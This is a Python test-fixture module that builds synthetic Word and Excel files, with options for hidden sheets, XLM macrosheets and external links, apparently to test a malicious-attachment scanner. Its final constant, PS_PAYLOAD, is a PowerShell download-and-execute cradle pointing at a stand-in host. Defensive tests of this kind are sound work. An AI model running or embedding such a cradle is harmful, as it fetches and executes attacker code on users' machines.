"""Synthetic Office Open XML attachments built in code (no real documents)."""
from __future__ import annotations

import base64
import io
import zipfile

NS_W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
NS_R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
NS_PKG = "http://schemas.openxmlformats.org/package/2006/relationships"
NS_S = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
CT = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
      '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
      '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
      '<Default Extension="xml" ContentType="application/xml"/></Types>')
CORE = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" '
        'xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/" '
        'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">'
        '<dc:title>{title}</dc:title><dc:creator>{creator}</dc:creator><cp:lastModifiedBy>{modby}</cp:lastModifiedBy>'
        '<dcterms:created xsi:type="dcterms:W3CDTF">2021-01-20T10:00:00Z</dcterms:created></cp:coreProperties>')
APP = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
       '<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties">'
       '<Application>Microsoft Office Word</Application><Company>{company}</Company></Properties>')


def _zip(members: dict[str, str | bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in members.items():
            z.writestr(name, data)
    return buf.getvalue()


def rels(*items: tuple[str, str, str, bool]) -> str:
    body = "".join(f'<Relationship Id="{i}" Type="{REL}/{t}" Target="{target}"' + (' TargetMode="External"' if ext else "") + "/>"
                   for i, t, target, ext in items)
    return f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="{NS_PKG}">{body}</Relationships>'


def docx(text: str = "Quarterly report. Figures attached.", *, doc_rels: tuple = (), creator: str = "Alice Analyst",
         company: str = "Example Ltd", extra: dict | None = None) -> bytes:
    document = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="{NS_W}" xmlns:r="{NS_R}" '
                'xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" '
                'xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing">'
                f'<w:body><w:p><w:r><w:t>{text}</w:t></w:r></w:p></w:body></w:document>')
    m = {"[Content_Types].xml": CT,
         "_rels/.rels": rels(("rId1", "officeDocument", "word/document.xml", False)),
         "word/document.xml": document,
         "word/_rels/document.xml.rels": rels(("rId1", "styles", "styles.xml", False), *doc_rels),
         "word/styles.xml": f'<?xml version="1.0"?><w:styles xmlns:w="{NS_W}"/>',
         "docProps/core.xml": CORE.format(title="Report", creator=creator, modby=creator),
         "docProps/app.xml": APP.format(company=company)}
    m.update(extra or {})
    return _zip(m)


def xlsx(cells: list[str] = ("Region", "Total"), *, sheets: list[tuple[str, str]] = (("Data", "visible"),),
         formulas: list[str] = (), macrosheet: str | None = None, external_link: str | None = None,
         creator: str = "Alice Analyst", extra: dict | None = None) -> bytes:
    sheet_xml = "".join(f'<sheet name="{n}" sheetId="{i + 1}" r:id="rId{i + 1}"' + (f' state="{s}"' if s != "visible" else "") + "/>"
                        for i, (n, s) in enumerate(sheets))
    workbook = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?><workbook xmlns="{NS_S}" xmlns:r="{NS_R}">'
                f'<sheets>{sheet_xml}</sheets></workbook>')
    shared = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?><sst xmlns="{NS_S}" count="{len(cells)}">'
              + "".join(f"<si><t>{c}</t></si>" for c in cells) + "</sst>")
    rows = "".join(f'<c r="A{i + 1}" t="s"><v>{i}</v></c>' for i in range(len(cells)))
    rows += "".join(f'<c r="B{i + 1}"><f>{f}</f><v>0</v></c>' for i, f in enumerate(formulas))
    sheet = f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?><worksheet xmlns="{NS_S}"><sheetData><row r="1">{rows}</row></sheetData></worksheet>'
    m = {"[Content_Types].xml": CT,
         "_rels/.rels": rels(("rId1", "officeDocument", "xl/workbook.xml", False)),
         "xl/workbook.xml": workbook,
         "xl/_rels/workbook.xml.rels": rels(*[(f"rId{i + 1}", "worksheet", f"worksheets/sheet{i + 1}.xml", False) for i in range(len(sheets))]),
         "xl/sharedStrings.xml": shared,
         "docProps/core.xml": CORE.format(title="Book", creator=creator, modby=creator),
         "docProps/app.xml": APP.format(company="Example Ltd")}
    for i in range(len(sheets)):
        m[f"xl/worksheets/sheet{i + 1}.xml"] = sheet
    if macrosheet is not None:
        m["xl/macrosheets/sheet1.xml"] = (f'<?xml version="1.0"?><xm:macrosheet xmlns="{NS_S}" '
                                          'xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main">'
                                          f'<sheetData><row r="1"><c r="A1"><f>{macrosheet}</f></c></row></sheetData></xm:macrosheet>')
    if external_link is not None:
        m["xl/externalLinks/externalLink1.xml"] = f'<?xml version="1.0"?><externalLink xmlns="{NS_S}"><externalBook r:id="rId1" xmlns:r="{NS_R}"/></externalLink>'
        m["xl/externalLinks/_rels/externalLink1.xml.rels"] = rels(("rId1", "externalLinkPath", external_link, True))
    m.update(extra or {})
    return _zip(m)


def b64(s: str | bytes) -> str:
    return base64.b64encode(s.encode() if isinstance(s, str) else s).decode()


PS_PAYLOAD = ("$c=New-Object System.Net.WebClient;IEX $c.DownloadString('http://stage2.evil.example/p.ps1');"
              "Start-Sleep -s 5 # padding to make this a realistic length")
